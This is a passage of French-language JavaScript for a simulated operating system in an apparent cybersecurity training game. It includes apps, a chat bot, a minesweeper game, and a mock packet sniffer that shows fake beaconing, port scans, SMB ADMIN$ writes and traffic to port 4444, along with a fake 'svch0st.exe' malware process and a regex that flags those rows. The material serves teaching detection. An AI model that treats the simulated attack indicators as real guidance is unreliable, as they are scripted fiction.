      w.corps.innerHTML = `<div class="os-mag">${Object.entries(APPS).filter(([, a]) => a[3]).map(([id, a]) => { const inst = s.apps.includes(id), cache = a[3] === 2; return `<div class="os-mag-it ${cache && !inst ? 'mystere' : ''}"><span>${cache && !inst ? '❔' : a[0]}</span><div><b>${cache && !inst ? '???' : a[1]}</b><small>${cache && !inst ? 'Logiciel introuvable dans le dépôt. Il faudra le dénicher ailleurs…' : a[2]}</small></div>${inst ? `<button class="btn" data-ou="${id}">Ouvrir</button>${['fichiers', 'terminal'].includes(id) ? '' : `<button class="btn" data-des="${id}">Désinstaller</button>`}` : cache ? '' : `<button class="btn primary" data-in="${id}">Installer</button>`}</div>`; }).join('')}</div>`;
      H.$$('[data-in]', w.corps).forEach(b => b.onclick = () => { installer(b.dataset.in); APPRENDER.magasin(w); });
      H.$$('[data-ou]', w.corps).forEach(b => b.onclick = () => ouvrir(b.dataset.ou));
      H.$$('[data-des]', w.corps).forEach(b => b.onclick = () => { s.apps = s.apps.filter(x => x !== b.dataset.des); ecrire(s); dessinerBureau(); APPRENDER.magasin(w); });
    },
    atlas(w) {
      w.fil ||= [['bot', `Bonjour ${s.user} ! Je suis Atlas, version messagerie. Pose-moi une question de cyber, ou demande « mission » pour un rappel de ton objectif.`]];
      const draw = () => { w.corps.innerHTML = `<div class="os-chat"><div class="os-chat-fil">${w.fil.map(([q, t]) => `<div class="os-msg ${q}">${q === 'bot' ? '◉ ' : ''}${esc(t).replace(/\n/g, '<br>')}</div>`).join('')}</div><form class="os-chat-in"><input placeholder="Écris à Atlas…" aria-label="message"><button class="btn primary">Envoyer</button></form></div>`; const f = H.$('.os-chat-fil', w.corps); f.scrollTop = f.scrollHeight;
        H.$('form', w.corps).onsubmit = e => { e.preventDefault(); const q = H.$('input', w.corps).value.trim(); if (!q) return; w.fil.push(['moi', q]);
          let r; if (/mission|objectif|aide/i.test(q)) r = `Session « ${sess().nom} » : ${sess().but}`; else if (/bonjour|salut/i.test(q)) r = 'Salut ! Tout est calme dans le hangar… pour l\'instant.'; else { try { r = (typeof Atlas !== 'undefined' ? Atlas.offline(q) : '') || ''; } catch { r = ''; } r = r.replace(/\*\*|`|#+\s/g, '') || 'Je n\'ai pas de réponse précise. Essaie avec d\'autres mots-clés (phishing, CVSS, VLAN, sauvegarde…).'; }
          w.fil.push(['bot', r]); draw(); H.$('input', w.corps).focus(); H.journal?.earn('os-messagerie'); }; };
      draw();
    },
    config(w) {
      w.corps.innerHTML = `<div class="os-cfg"><h4>🖼️ Fond d'écran</h4><div class="os-fonds">${Object.entries(FONDS).map(([k, f]) => `<button data-fond="${k}" class="${s.fond === k ? 'on' : ''}" style="background:${f}" title="${k}"></button>`).join('')}</div>
        <h4>🎨 Couleur d'accent</h4><input type="color" data-acc value="${s.accent}">
        <h4>💼 Session et mission</h4>${Object.entries(SESSIONS).map(([k, x]) => `<label class="os-sess"><input type="radio" name="sess" value="${k}" ${s.session === k ? 'checked' : ''}> <b>${esc(x.nom)}</b>${s.mission[k]?.fini ? ' ✅' : ''}<small>${esc(x.but)}</small></label>`).join('')}
        <h4>♻️ Système</h4><button class="btn" data-reset>Réinitialiser H51 OS</button></div>`;
      H.$$('[data-fond]', w.corps).forEach(b => b.onclick = () => { s.fond = b.dataset.fond; ecrire(s); H.$('.os-ecran', v).style.background = FONDS[s.fond]; APPRENDER.config(w); });
      H.$('[data-acc]', w.corps).oninput = e => { s.accent = e.target.value; ecrire(s); H.$('.os', v).style.setProperty('--os-acc', s.accent); };
      H.$$('[name=sess]', w.corps).forEach(r => r.onchange = () => { s.session = r.value; s.user = SESSIONS[r.value].user; ecrire(s); demarrer(); });
      H.$('[data-reset]', w.corps).onclick = () => { if (!confirm('Réinitialiser H51 OS (applications, notes, missions) ?')) return; localStorage.removeItem(K); s = lire(); demarrer(); };
    },
    notes(w) { w.corps.innerHTML = `<textarea class="os-notes" spellcheck="false">${esc(s.notes)}</textarea>`; H.$('textarea', w.corps).oninput = e => { s.notes = e.target.value; ecrire(s); }; },
    calc(w) {
      w.corps.innerHTML = `<div class="os-calc"><input class="os-calc-e" placeholder="ex. 0xFF + 0b1010 * 3" spellcheck="false"><div class="os-calc-r"></div><p class="hint">Opérations + − * / % ( ) &amp; | ^ &lt;&lt; &gt;&gt;, nombres décimaux, 0x… et 0b…</p></div>`;
      const e = H.$('.os-calc-e', w.corps), r = H.$('.os-calc-r', w.corps);
      e.oninput = () => { const x = e.value.trim(); if (!x) return r.innerHTML = ''; if (!/^[\s\d+\-*/%()&|^<>xXa-fA-FbB.]+$/.test(x)) return r.textContent = 'Expression non autorisée'; try { const n = Function('"use strict";return (' + x + ')')(); if (typeof n !== 'number' || !isFinite(n)) throw 0; const i = Math.trunc(n); r.innerHTML = `<div>DEC <b>${n}</b></div><div>HEX <b>0x${(i >>> 0).toString(16).toUpperCase()}</b></div><div>BIN <b>${(i >>> 0).toString(2)}</b></div><div>ASCII <b>${i >= 32 && i < 127 ? esc(String.fromCharCode(i)) : '—'}</b></div>`; } catch { r.textContent = '…'; } };
    },
    hexview(w) {
      const L = []; const parcours = (n, c) => Object.entries(n.d || {}).forEach(([k, x]) => x.d ? (!x.verrou || mis().deverr?.[k]) && parcours(x, c + '/' + k) : L.push(c + '/' + k)); parcours(fs(), '');
      w.corps.innerHTML = `<div class="os-hex"><select>${L.map(p => `<option>${esc(p)}</option>`).join('')}</select><pre class="os-pre"></pre></div>`;
      const sel = H.$('select', w.corps), pre = H.$('pre', w.corps);
      const aff = () => { const n = getNode(fs(), sel.value), b = new TextEncoder().encode(n?.pkg ? 'H51PKG\0' + n.pkg : n?.f || ''); let o = ''; for (let i = 0; i < Math.min(b.length, 512); i += 16) { const c = [...b.slice(i, i + 16)]; o += i.toString(16).padStart(6, '0') + '  ' + c.map(x => x.toString(16).padStart(2, '0')).join(' ').padEnd(48) + '  ' + c.map(x => x >= 32 && x < 127 ? String.fromCharCode(x) : '.').join('') + '\n'; } pre.textContent = o || '(vide)'; };
      sel.onchange = aff; aff();
    },
    renifleur(w) {
      const S = sess(); let n = 0;
      w.corps.innerHTML = `<div class="os-snif"><table><tr><th>#</th><th>Source</th><th>Destination</th><th>Proto</th><th>Info</th></tr></table></div>`;
      const tb = H.$('table', w.corps);
      const t = setInterval(() => {
        if (!document.body.contains(w.el)) return clearInterval(t);
        const L = H.reseau?.hotes() || [], h = L[Math.floor(Math.random() * L.length)] || { ip: '10.51.20.10' }, I = H.reseau?.incident();
        let row = [S.ip, h.ip, 'DNS', `requête A ${['intranet.h51', 'maj.h51', 'siem.h51'][n % 3]}`];
        if (s.session === 'valdorne' && !s.tues.includes('svch0st.exe') && n % 3 === 0) row = [S.ip, '203.0.113.66', 'HTTPS', 'POST /beacon (balise toutes les 60 s)'];
        else if (I?.type === 'scan' && n % 2 === 0) row = ['10.51.50.100', h.ip, 'TCP', `SYN → port ${[22, 80, 445, 3389, 5432][n % 5]}`];
        else if (I?.type === 'ddos') row = [`198.51.100.${n % 250}`, '172.16.51.10', 'HTTP', 'GET / (flot)'];
        else if (I?.type === 'ver' && n % 2 === 0) row = ['10.51.30.11', `10.51.30.${12 + n % 4}`, 'SMB', 'tentative d\'écriture ADMIN$'];
        else if (I?.type === 'intrus' && n % 2 === 0) row = ['10.51.40.66', '203.0.113.99', 'TCP', 'flux sortant inhabituel :4444'];
        n++; const tr = document.createElement('tr'); tr.innerHTML = `<td>${n}</td><td>${row[0]}</td><td>${row[1]}</td><td>${row[2]}</td><td>${esc(row[3])}</td>`; if (/beacon|SYN|flot|ADMIN|4444/.test(row[3])) tr.className = 'mal'; tb.appendChild(tr); if (tb.rows.length > 60) tb.deleteRow(1); w.corps.scrollTop = 1e6;
      }, 900); w.fin = () => clearInterval(t);
    },
    demineur(w) {
      const N = 8, M = 9; let g = null, fini = false;
      const neuf = () => { g = Array.from({ length: N * N }, () => ({ m: 0, o: 0, f: 0 })); let k = 0; while (k < M) { const i = Math.floor(Math.random() * N * N); if (!g[i].m) { g[i].m = 1; k++; } } fini = false; };
      const vois = i => { const x = i % N, y = Math.floor(i / N), L = []; for (let dy = -1; dy <= 1; dy++) for (let dx = -1; dx <= 1; dx++) { const a = x + dx, b = y + dy; if ((dx || dy) && a >= 0 && b >= 0 && a < N && b < N) L.push(b * N + a); } return L; };
      const nb = i => vois(i).filter(j => g[j].m).length;
      const ouvre = i => { if (g[i].o || g[i].f) return; g[i].o = 1; if (!g[i].m && !nb(i)) vois(i).forEach(ouvre); };
      const draw = () => { const gagne = g.every(c => c.m || c.o); w.corps.innerHTML = `<div class="os-mines"><div class="os-mines-g">${g.map((c, i) => `<button data-c="${i}" class="${c.o ? 'o' : ''}">${c.f ? '🚩' : c.o ? (c.m ? '💥' : nb(i) || '') : ''}</button>`).join('')}</div><p>${fini ? (gagne ? '🏆 Gagné !' : '💥 Perdu !') : 'Clic : ouvrir · clic droit : drapeau'} <button class="btn" data-n>Nouvelle partie</button></p></div>`;
        H.$$('[data-c]', w.corps).forEach(b => { b.onclick = () => { if (fini) return; const i = +b.dataset.c; ouvre(i); if (g[i].m) { fini = true; g.forEach(c => { if (c.m) c.o = 1; }); } if (g.every(c => c.m || c.o)) { fini = true; H.journal?.earn('os-demineur'); } draw(); }; b.oncontextmenu = e => { e.preventDefault(); if (!fini) { g[+b.dataset.c].f ^= 1; draw(); } }; });
        H.$('[data-n]', w.corps).onclick = () => { neuf(); draw(); }; };
      neuf(); draw();
    },
    radar(w) {
      const L = H.reseau?.hotes() || [], VL = H.reseau?.VL || [];
      w.corps.innerHTML = `<div class="os-radar"><svg viewBox="0 0 300 300"><circle cx="150" cy="150" r="140" fill="#03140e" stroke="#1f6"/>${[100, 60, 20].map(r => `<circle cx="150" cy="150" r="${r}" fill="none" stroke="#1f63"/>`).join('')}<line class="os-balai" x1="150" y1="150" x2="150" y2="10" stroke="#1f6" stroke-width="2"/>${L.map((h, i) => { const a = i / L.length * Math.PI * 2, r = 40 + (VL.findIndex(x => x[0] === h.vlan) % 3) * 35, col = h.isole ? '#888' : h.comp ? '#f44' : '#1f6'; return `<g><circle cx="${150 + Math.cos(a) * r}" cy="${150 + Math.sin(a) * r}" r="4" fill="${col}"/><text x="${150 + Math.cos(a) * r + 6}" y="${150 + Math.sin(a) * r + 3}" font-size="7" fill="${col}">${esc(h.nom)}</text></g>`; }).join('')}</svg><p class="hint">Points rouges : hôtes compromis. Gris : isolés.</p></div>`;
    },
    ombre(w) {
      w.corps.innerHTML = `<canvas class="os-ombre-c"></canvas><div class="os-ombre-t">ECHO// je veille.</div>`;
      const c = H.$('canvas', w.corps), x = c.getContext('2d'); let cols = [];
      const t = setInterval(() => { if (!document.body.contains(w.el)) return clearInterval(t); const W = c.width = w.corps.clientWidth, Hh = c.height = w.corps.clientHeight; if (cols.length !== Math.ceil(W / 12)) cols = Array.from({ length: Math.ceil(W / 12) }, () => Math.random() * Hh); x.fillStyle = '#000'; x.fillRect(0, 0, W, Hh); x.fillStyle = '#2bb3a3'; x.font = '12px monospace'; cols.forEach((y, i) => { x.fillText('01ECHO51'[Math.floor(Math.random() * 8)], i * 12, y); cols[i] = y > Hh ? 0 : y + 12; }); }, 80); w.fin = () => clearInterval(t);
    },
  };

  /* ---------- processus et menace ---------- */
  function listeProcs() {
    const L = PROC_SYS.map(([nom, cpu, user, pid]) => ({ pid, nom, user, cpu: cpu + Math.floor(Math.random() * 3), mem: 20 + pid * 7, chemin: '/system/' + nom, signe: 1 }));
    ws.forEach((w, i) => L.push({ pid: 100 + i, nom: w.app === 'texte' ? 'visionneuse' : w.app, user: s.user, cpu: Math.floor(Math.random() * 6), mem: 40 + i * 13, chemin: '/apps/' + w.app, signe: 1 }));
    if (procMal) L.push({ pid: 666, nom: 'svch0st.exe', user: s.user, cpu: 38 + Math.floor(Math.random() * 20), mem: 212, net: '203.0.113.66:443', chemin: 'C:\\Users\\Public\\svch0st.exe', signe: 0, mal: 1 });
    return L;
  }
  function tuer(p) {
    if (p.pid < 10) return `Impossible de terminer ${p.nom} : processus système protégé.`;
    if (p.mal) { procMal = false; s.tues.push(p.nom); ecrire(s); objectif('processus', 'processus malveillant svch0st.exe arrêté'); H.journal?.log('h51os', 'H51 OS : processus svch0st.exe arrêté'); return `${p.nom} (PID ${p.pid}) terminé. Bien vu : c'était un faux svchost !`; }
    const w = ws[p.pid - 100]; if (w) fermer(w); return `${p.nom} terminé.`;
  }
  const procs = () => ws.filter(w => w.app === 'taches').forEach(w => w.redraw?.());

  /* ---------- démarrage ---------- */
  function demarrer() {
    ws.forEach(w => w.fin?.()); ws = []; timers.forEach(clearInterval); timers = [];
    procMal = s.session === 'valdorne' && !s.tues.includes('svch0st.exe');
    const S = sess();
    v.innerHTML = `<div class="room-head"><div><div class="stencil" style="color:#2bb3a3">🖥️ Systèmes</div><h1>H51 OS</h1><p>Le système d'exploitation des ordinateurs du hangar. Fenêtres, fichiers, terminal, intranet, tâches, applications à installer… et des logiciels cachés à découvrir. Chaque mission a son propre système de fichiers.</p></div></div>
      <div class="os" style="--os-acc:${s.accent}"><div class="os-boot"><div>H51 OS 4.3</div><small>Démarrage de ${esc(S.hote)}…</small><i></i></div>
        <div class="os-ecran" style="background:${FONDS[s.fond]}"><div class="os-icones"></div><div class="os-mission">💼 <b>${esc(S.nom)}</b><small>${esc(S.but)}</small>${s.mission[s.session]?.fini ? '<em>✅ Mission accomplie</em>' : ''}</div></div>
        <div class="os-barre"><button class="os-demarrer">◉ H51</button><div class="os-fenetres"></div><button class="os-cloche" title="Notifications">🔔 <b>${s.notifs.length}</b></button><span class="os-heure"></span></div>
        <div class="os-menu" hidden><div class="os-menu-u">👤 ${esc(S.user)}@${esc(S.hote)}</div>${s.apps.map(a => `<button data-m="${a}">${APPS[a][0]} ${APPS[a][1]}</button>`).join('')}<button data-m="__quit">⏻ Quitter H51 OS</button></div></div>`;
    dessinerBureau();
    H.$('.os-mission', v).onclick = e => e.currentTarget.classList.toggle('ouvert');
    const menu = H.$('.os-menu', v);
    H.$('.os-demarrer', v).onclick = e => { e.stopPropagation(); menu.innerHTML = `<div class="os-menu-u">👤 ${esc(S.user)}@${esc(S.hote)}</div>` + s.apps.map(a => `<button data-m="${a}">${APPS[a][0]} ${APPS[a][1]}</button>`).join('') + '<button data-m="__quit">⏻ Quitter H51 OS</button>'; menu.hidden = !menu.hidden; H.$$('[data-m]', menu).forEach(b => b.onclick = () => { menu.hidden = true; if (b.dataset.m === '__quit') history.length > 1 ? history.back() : (location.hash = ''); else ouvrir(b.dataset.m); }); };
    v.onclick = e => { if (!e.target.closest('.os-menu,.os-demarrer')) menu.hidden = true; };
    H.$('.os-cloche', v).onclick = () => ouvrir('notifs');
    const hr = () => { const e = H.$('.os-heure', v); if (e) e.textContent = new Date().toLocaleTimeString('fr-FR', { hour: '2-digit', minute: '2-digit' }); }; hr(); timers.push(setInterval(hr, 15000));
    const b0 = ++boot; setTimeout(() => { if (b0 !== boot) return; H.$('.os-boot', v)?.remove(); notifier(`Session ouverte : ${S.nom}`, '💻'); if (procMal) setTimeout(() => b0 === boot && notifier('Le ventilateur tourne à fond… un processus consomme beaucoup de CPU.', '🌀'), 2500); if (s.session === 'agent' && !s.apps.includes('radar')) setTimeout(() => b0 === boot && s.session === 'agent' && notifier('Nouveau fichier dans Téléchargements : radar_setup.h51pkg', '⬇️'), 5000); }, 1300);
    H.journal?.earn('os-demarre');
  }

  H.view('h51os', {
    title: 'H51 OS', icon: 'h51os', sub: 'Le système d\'exploitation du hangar', zone: 'Systèmes',
    render(view) { v = view; s = lire(); const q = new URLSearchParams(location.hash.split('?')[1] || ''); if (q.get('session') && SESSIONS[q.get('session')]) { s.session = q.get('session'); s.user = SESSIONS[s.session].user; ecrire(s); } demarrer(); H.journal?.log('h51os', `H51 OS démarré (${sess().nom})`); },
  });
  H.h51os = { SESSIONS, APPS, gains: () => Object.values(lire().mission || {}).filter(m => m.fini).length * 40 };

  // un ordinateur dans chaque salle : bouton « Allumer l'ordinateur » ajouté à l'en-tête des salles et lieux
  function bouton() {
    const id = location.hash.slice(1).split(/[?-]/)[0]; if (!id || id === 'h51os') return;
    const tete = document.querySelector('#view .room-head, main .room-head, .room-head'); if (!tete || tete.querySelector('.os-allumer')) return;
    const b = document.createElement('a'); b.className = 'os-allumer'; b.href = '#h51os'; b.title = 'Allumer l\'ordinateur de la salle (H51 OS)'; b.innerHTML = '🖥️ <span>Ordinateur</span>';
    (tete.firstElementChild || tete).appendChild(b);
  }
  const relancer = () => [500, 1400, 2600].forEach(t => setTimeout(bouton, t));
  window.addEventListener('hashchange', () => { relancer(); if (!location.hash.startsWith('#h51os') && ws.length + timers.length) { ws.forEach(w => w.fin?.()); ws = []; timers.forEach(clearInterval); timers = []; } }); relancer();
})();
